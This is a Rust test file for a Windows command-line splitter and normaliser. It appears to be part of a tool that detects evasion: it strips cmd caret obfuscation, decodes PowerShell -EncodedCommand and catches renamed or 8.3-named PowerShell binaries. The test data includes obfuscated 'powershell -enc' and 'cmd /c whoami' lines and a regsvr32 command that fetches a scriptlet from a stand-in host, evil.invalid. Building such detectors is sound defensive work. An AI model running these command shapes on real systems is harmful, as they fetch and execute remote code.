//! Command-line splitting (#329).

use proptest::prelude::*;

use super::*;

fn join(args: &[String]) -> String {
    let mut line = String::new();
    let Some((name, rest)) = args.split_first() else {
        return line;
    };
    if name.contains('"') {
        line.push_str(name);
    } else {
        line.push('"');
        line.push_str(name);
        line.push('"');
    }
    for arg in rest {
        line.push_str(" \"");
        let mut slashes = 0;
        for c in arg.chars() {
            match c {
                '\\' => slashes += 1,
                '"' => {
                    line.extend(std::iter::repeat_n('\\', 2 * slashes + 1));
                    slashes = 0;
                }
                _ => {
                    line.extend(std::iter::repeat_n('\\', slashes));
                    slashes = 0;
                }
            }
            if c != '\\' {
                line.push(c);
            }
        }
        line.extend(std::iter::repeat_n('\\', 2 * slashes));
        line.push('"');
    }
    line
}

#[test]
fn splits_as_command_line_to_argv_and_wines_table() {
    let cases: &[(&str, &[&str])] = &[
        ("", &[]),
        ("a.exe", &["a.exe"]),
        ("a.exe b c", &["a.exe", "b", "c"]),
        ("a.exe  b\t\tc  ", &["a.exe", "b", "c"]),
        (
            r#""C:\Program Files\a.exe" -x"#,
            &[r"C:\Program Files\a.exe", "-x"],
        ),
        (r#""C:\a b\x.exe"y z"#, &[r"C:\a b\x.exe", "y", "z"]),
        (r#"a.exe "b c" d"#, &["a.exe", "b c", "d"]),
        (r#"a.exe "a""b""#, &["a.exe", r#"a"b"#]),
        (r#"a.exe a\\\"b"#, &["a.exe", r#"a\"b"#]),
        (r#"a.exe a\\"b c" d"#, &["a.exe", r"a\b c", "d"]),
        (r"a.exe C:\dir\ x", &["a.exe", r"C:\dir\", "x"]),
        (r#"a.exe "C:\dir\\" x"#, &["a.exe", r"C:\dir\", "x"]),
        (r#"a.exe "unterminated arg"#, &["a.exe", "unterminated arg"]),
        (r#"a.exe """#, &["a.exe", ""]),
        (" a.exe", &["", "a.exe"]),
        (r#"C:\a\b.exe "#, &[r"C:\a\b.exe"]),
        (r#""unterminated name"#, &["unterminated name"]),
        // Wine's CommandLineToArgvW table (dlls/shell32/tests/shlexec.c)
        ("exe", &["exe"]),
        (
            "exe arg1 arg2 \"arg three\" 'four five` six\\ $even)",
            &[
                "exe",
                "arg1",
                "arg2",
                "arg three",
                "'four",
                "five`",
                "six\\",
                "$even)",
            ],
        ),
        (
            "exe arg=1 arg-2 three\tfour\rfour\nfour ",
            &["exe", "arg=1", "arg-2", "three", "four\rfour\nfour"],
        ),
        (
            "exe arg\"one\" \"second\"arg thirdarg ",
            &["exe", "argone", "secondarg", "thirdarg"],
        ),
        ("exe arg1 \"unclosed", &["exe", "arg1", "unclosed"]),
        ("exe arg1 \"", &["exe", "arg1", ""]),
        (
            "exe \"one^\" \"arg\"&two three|four",
            &["exe", "one^", "arg&two", "three|four"],
        ),
        ("exe %TMPDIR% %2", &["exe", "%TMPDIR%", "%2"]),
        (
            "exe o\\ne t\\\\wo t\\\\\\ree f\\\\\\\\our ",
            &["exe", "o\\ne", "t\\\\wo", "t\\\\\\ree", "f\\\\\\\\our"],
        ),
        (
            "exe \"o\\ne\" \"t\\\\wo\" \"t\\\\\\ree\" \"f\\\\\\\\our\" ",
            &["exe", "o\\ne", "t\\\\wo", "t\\\\\\ree", "f\\\\\\\\our"],
        ),
        (
            "exe \\\"one \\\\\"two\" \\\\\\\"three \\\\\\\\\"four\" end",
            &["exe", "\"one", "\\two", "\\\"three", "\\\\four", "end"],
        ),
        (
            "exe \"one\\\" still\" \"two\\\\\" \"three\\\\\\\" still\" \"four\\\\\\\\\" end",
            &[
                "exe",
                "one\" still",
                "two\\",
                "three\\\" still",
                "four\\\\",
                "end",
            ],
        ),
        ("exe two\"\"quotes next", &["exe", "twoquotes", "next"]),
        (
            "exe three\"\"\"quotes next",
            &["exe", "three\"quotes", "next"],
        ),
        (
            "exe four\"\"\"\" quotes\" next 4%3=1",
            &["exe", "four\" quotes", "next", "4%3=1"],
        ),
        (
            "exe five\"\"\"\"\"quotes next",
            &["exe", "five\"quotes", "next"],
        ),
        (
            "exe six\"\"\"\"\"\"quotes next",
            &["exe", "six\"\"quotes", "next"],
        ),
        (
            "exe seven\"\"\"\"\"\"\" quotes\" next 7%3=1",
            &["exe", "seven\"\" quotes", "next", "7%3=1"],
        ),
        (
            "exe twelve\"\"\"\"\"\"\"\"\"\"\"\"quotes next",
            &["exe", "twelve\"\"\"\"quotes", "next"],
        ),
        (
            "exe thirteen\"\"\"\"\"\"\"\"\"\"\"\"\" quotes\" next 13%3=1",
            &["exe", "thirteen\"\"\"\" quotes", "next", "13%3=1"],
        ),
        ("exe \"two\"\"quotes next", &["exe", "two\"quotes", "next"]),
        ("exe \"two\"\" next", &["exe", "two\"", "next"]),
        (
            "exe \"three\"\"\" quotes\" next 4%3=1",
            &["exe", "three\" quotes", "next", "4%3=1"],
        ),
        (
            "exe \"four\"\"\"\"quotes next",
            &["exe", "four\"quotes", "next"],
        ),
        (
            "exe \"five\"\"\"\"\"quotes next",
            &["exe", "five\"\"quotes", "next"],
        ),
        (
            "exe \"six\"\"\"\"\"\" quotes\" next 7%3=1",
            &["exe", "six\"\" quotes", "next", "7%3=1"],
        ),
        (
            "exe \"eleven\"\"\"\"\"\"\"\"\"\"\"quotes next",
            &["exe", "eleven\"\"\"\"quotes", "next"],
        ),
        (
            "exe \"twelve\"\"\"\"\"\"\"\"\"\"\"\" quotes\" next 13%3=1",
            &["exe", "twelve\"\"\"\" quotes", "next", "13%3=1"],
        ),
        (
            "exe \"the crazy \\\\\"\"\"\\\\\" quotes",
            &["exe", "the crazy \\\"\\", "quotes"],
        ),
        ("exe\"file\"path arg1", &["exe\"file\"path", "arg1"]),
        ("exe\"file\"path\targ1", &["exe\"file\"path", "arg1"]),
        ("exe\"path\\ arg1", &["exe\"path\\", "arg1"]),
        ("\\\"exe \"arg one\"", &["\\\"exe", "arg one"]),
        ("\"spaced exe\" \"next arg\"", &["spaced exe", "next arg"]),
        ("\"spaced exe\"\t\"next arg\"", &["spaced exe", "next arg"]),
        ("\"exe\"arg\" one\" argtwo", &["exe", "arg one", "argtwo"]),
        (
            "\"spaced exe\\\"arg1 arg2",
            &["spaced exe\\", "arg1", "arg2"],
        ),
        ("\"two\"\" arg1 ", &["two", " arg1 "]),
        ("\"three\"\"\" arg2", &["three", "", "arg2"]),
        ("\"four\"\"\"\"arg1", &["four", "\"arg1"]),
        (" \"arg\"one argtwo", &["", "argone", "argtwo"]),
        // Anti-evasion shapes
        (r#""a.exe"--blocked x"#, &["a.exe", "--blocked", "x"]),
        (r#""C:\x y\a.exe"-s"#, &[r"C:\x y\a.exe", "-s"]),
        (r#"a"b"c.exe -s"#, &[r#"a"b"c.exe"#, "-s"]),
        (r#"C:\dir\"a.exe -s"#, &[r#"C:\dir\"a.exe"#, "-s"]),
        (r#"a.exe "x"" --blocked"#, &["a.exe", r#"x""#, "--blocked"]),
        (r#"test.exe "0 1"" 2"#, &["test.exe", r#"0 1""#, "2"]),
        (r#"test.exe "0 1""" 2"#, &["test.exe", r#"0 1" 2"#]),
        (r#"a.exe \\"" b"#, &["a.exe", r"\", "b"]),
        (r#"a.exe \\\""" b"#, &["a.exe", r#"\""#, "b"]),
        (r#"a.exe "x\\" y"#, &["a.exe", r"x\", "y"]),
        (r#"a.exe "" b"#, &["a.exe", "", "b"]),
        (r#""" b"#, &["", "b"]),
        ("a.exe b \t ", &["a.exe", "b"]),
        ("\"a.exe\" \t", &["a.exe"]),
    ];
    for &(line, args) in cases {
        assert_eq!(split_args(line), args, "{line:?}");
    }

    let args = split_args("a.exe -r -t 30");
    for (idx, want) in [
        (0, Some("a.exe")),
        (1, Some("-r")),
        (3, Some("30")),
        (4, None),
        (-1, Some("30")),
        (-4, Some("a.exe")),
        (-5, None),
        (i16::MIN, None),
    ] {
        assert_eq!(arg_at(&args, idx), want, "{idx}");
    }
    assert_eq!(arg_at(&[], -1), None);
}

proptest! {
    #[test]
    fn splitting_is_bounded(line in ".{0,200}") { prop_assert!(split_args(&line).len() <= line.len() + 1); }

    #[test]
    fn splitting_is_stable(line in r#"[ab "\\\t]{0,40}"#) {
        let args = split_args(&line);
        prop_assert_eq!(split_args(&join(&args)), args);
    }

    #[test]
    fn simple_arguments_round_trip(args in prop::collection::vec("[A-Za-z0-9._:/=-]{1,12}", 1..8)) {
        prop_assert_eq!(split_args(&args.join(" ")), args);
    }

    #[test]
    fn normalize_cmdline_is_bounded_and_never_panics(line in ".{0,200}") {
        let n = normalize_cmdline(&line, None);
        prop_assert!(n.args.len() <= line.len() + 1);
        // Normalising the already-normalised text is stable on dash folding.
        prop_assert_eq!(normalize_dashes(&n.normalized), n.normalized);
    }
}

#[test]
fn cmd_caret_and_quote_obfuscation_is_stripped() {
    assert_eq!(
        strip_cmd_obfuscation(r#"p^o^w^e^r^s^h^e^l^l -e^n^c AAAA"#),
        "powershell -enc AAAA"
    );
    assert_eq!(
        strip_cmd_obfuscation(r#"c""m""d /c w^h^o^a^m^i"#),
        "cmd /c whoami"
    );
    // Carets inside quotes are preserved literally by cmd.exe.
    assert_eq!(strip_cmd_obfuscation(r#"echo "a^b""#), r#"echo "a^b""#);

    let norm = normalize_cmdline(
        r#"cmd.exe /c p^o^w^e^r^s^h^e^l^l -e^n^c SQBFAFgA"#,
        Some("cmd.exe"),
    );
    assert_eq!(
        norm.args,
        vec!["cmd.exe", "/c", "powershell", "-enc", "SQBFAFgA"]
    );
}

#[test]
fn unicode_dashes_and_powershell_abbreviations_canonicalize_by_edition() {
    use base64::Engine as _;
    let payload = "Write-Output 'hi'";
    let utf16: Vec<u8> = payload.encode_utf16().flat_map(u16::to_le_bytes).collect();
    let b64 = base64::engine::general_purpose::STANDARD.encode(utf16);

    for raw in [
        format!("powershell.exe -eNc {b64}"),
        format!("powershell.exe \u{2013}enc {b64}"),
        format!("powershell.exe \u{2014}ec {b64}"),
        format!("powershell.exe \u{2015}e {b64}"),
        format!("powershell.exe /e {b64}"),
        format!("pwsh.exe -EncodedCommand {b64}"),
    ] {
        let norm = normalize_cmdline(&raw, None);
        assert!(
            norm.param_keys.iter().any(|k| k == "EncodedCommand"),
            "missing EncodedCommand for {raw:?}: {:?}",
            norm.param_keys
        );
        assert_eq!(norm.decoded_text.as_deref(), Some(payload), "for {raw:?}");
    }

    // Version-aware differences: -Version exists in Windows PowerShell 5.1, not PS 7.
    assert_eq!(
        canonicalize_powershell_param("-v", PowerShellEdition::WindowsPowerShell51),
        Some("Version")
    );
    assert_eq!(
        canonicalize_powershell_param("-v", PowerShellEdition::PowerShell7),
        Some("Version")
    );
    assert_eq!(
        canonicalize_powershell_param("-c", PowerShellEdition::WindowsPowerShell51),
        Some("Command")
    );
    assert_eq!(
        canonicalize_powershell_param("-ep", PowerShellEdition::WindowsPowerShell51),
        Some("ExecutionPolicy")
    );
    assert_eq!(
        canonicalize_powershell_param("-nop", PowerShellEdition::PowerShell7),
        Some("NoProfile")
    );
    assert_eq!(
        canonicalize_powershell_param("-w", PowerShellEdition::PowerShell7),
        Some("WindowStyle")
    );
}

#[test]
fn utf8_base64_fallback_decodes_cleanly() {
    use base64::Engine as _;
    let b64_utf8 = base64::engine::general_purpose::STANDARD.encode("Get-Process");
    assert_eq!(
        decode_base64_utf8(&b64_utf8).as_deref(),
        Some("Get-Process")
    );
}

#[test]
fn powershell_83_short_names_and_original_filename_trigger_canonicalization_and_decode() {
    use base64::Engine as _;
    let payload = "Get-Process";
    let utf16: Vec<u8> = payload.encode_utf16().flat_map(u16::to_le_bytes).collect();
    let b64 = base64::engine::general_purpose::STANDARD.encode(utf16);

    assert_eq!(
        PowerShellEdition::from_image(r"C:\Windows\System32\WindowsPowerShell\v1.0\POWERS~1.EXE"),
        Some(PowerShellEdition::WindowsPowerShell51)
    );
    assert_eq!(
        PowerShellEdition::from_image("POWERS~2.EXE"),
        Some(PowerShellEdition::WindowsPowerShell51)
    );
    assert_eq!(
        PowerShellEdition::from_image("POWER~10.EXE"),
        Some(PowerShellEdition::WindowsPowerShell51)
    );
    assert_eq!(
        PowerShellEdition::from_image("PWSH~1.EXE"),
        Some(PowerShellEdition::PowerShell7)
    );
    assert_eq!(
        PowerShellEdition::from_image("pwsh.dll"),
        Some(PowerShellEdition::PowerShell7)
    );
    assert_eq!(PowerShellEdition::from_image("powercfg.exe"), None);
    assert_eq!(PowerShellEdition::from_image("POWERC~1.EXE"), None);
    assert_eq!(PowerShellEdition::from_image("powers~abc.exe"), None);
    assert_eq!(PowerShellEdition::from_image("pow~1.exe"), None);

    // 8.3 short-name argv[0] triggers PowerShell canonicalization + Base64 decode.
    let short_ps = normalize_cmdline(&format!("POWERS~1.EXE -v 2 -eNc {b64}"), None);
    assert_eq!(
        short_ps.powershell_edition,
        Some(PowerShellEdition::WindowsPowerShell51)
    );
    assert!(short_ps.param_keys.iter().any(|k| k == "Version=2"));
    assert!(short_ps.param_keys.iter().any(|k| k == "EncodedCommand"));
    assert_eq!(short_ps.decoded_text.as_deref(), Some(payload));

    let short_pwsh = normalize_cmdline(&format!("PWSH~1.EXE -enc {b64}"), None);
    assert_eq!(
        short_pwsh.powershell_edition,
        Some(PowerShellEdition::PowerShell7)
    );
    assert!(short_pwsh.param_keys.iter().any(|k| k == "EncodedCommand"));
    assert_eq!(short_pwsh.decoded_text.as_deref(), Some(payload));

    // Renamed binary matched via OriginalFileName (including `pwsh.dll`).
    let renamed = normalize_cmdline_with_original_filename(
        &format!(r"C:\Temp\mytool.exe -v 2 -eNc {b64}"),
        Some(r"C:\Temp\mytool.exe"),
        Some("PowerShell.EXE"),
    );
    assert_eq!(
        renamed.powershell_edition,
        Some(PowerShellEdition::WindowsPowerShell51)
    );
    assert!(renamed.param_keys.iter().any(|k| k == "Version=2"));
    assert!(renamed.param_keys.iter().any(|k| k == "EncodedCommand"));
    assert_eq!(renamed.decoded_text.as_deref(), Some(payload));

    let renamed_pwsh_dll =
        normalize_cmdline(&format!(r"C:\Temp\mytool.exe -eNc {b64}"), Some("pwsh.dll"));
    assert_eq!(
        renamed_pwsh_dll.powershell_edition,
        Some(PowerShellEdition::PowerShell7)
    );
    assert_eq!(renamed_pwsh_dll.decoded_text.as_deref(), Some(payload));

    // Renamed image_hint does not mask a PowerShell argv[0].
    let fallback_argv0 = normalize_cmdline(
        &format!("powershell.exe -eNc {b64}"),
        Some(r"C:\Temp\wrapper.exe"),
    );
    assert_eq!(
        fallback_argv0.powershell_edition,
        Some(PowerShellEdition::WindowsPowerShell51)
    );
    assert_eq!(fallback_argv0.decoded_text.as_deref(), Some(payload));
}

#[test]
fn normalize_cmdline_strips_quotes_collapses_whitespace_and_keeps_switch_paths() {
    let wmic = normalize_cmdline(
        "wmic.exe   \"process\"\t\"call\"   \"create\" calc.exe",
        None,
    );
    assert_eq!(wmic.normalized, "wmic.exe process call create calc.exe");

    let regsvr = normalize_cmdline(
        "regsvr32 /s /u \u{2013}i:\"http://evil.invalid/a.sct\" \"scrobj\".\"dll\"",
        None,
    );
    assert_eq!(
        regsvr.normalized,
        "regsvr32 /s /u -i:http://evil.invalid/a.sct scrobj.dll"
    );
    assert!(
        regsvr
            .param_keys
            .iter()
            .any(|k| k == "i=http://evil.invalid/a.sct")
    );

    // Switch value containing `\` is kept, while POSIX paths like `/usr/bin/tool` are not switches.
    let regsvr_local = normalize_cmdline(r"regsvr32 /i:C:\Temp\a.sct /usr/bin/tool", None);
    assert!(
        regsvr_local
            .param_keys
            .iter()
            .any(|k| k == r"i=C:\Temp\a.sct")
    );
    assert!(
        !regsvr_local
            .param_keys
            .iter()
            .any(|k| k.contains("usr/bin"))
    );
}
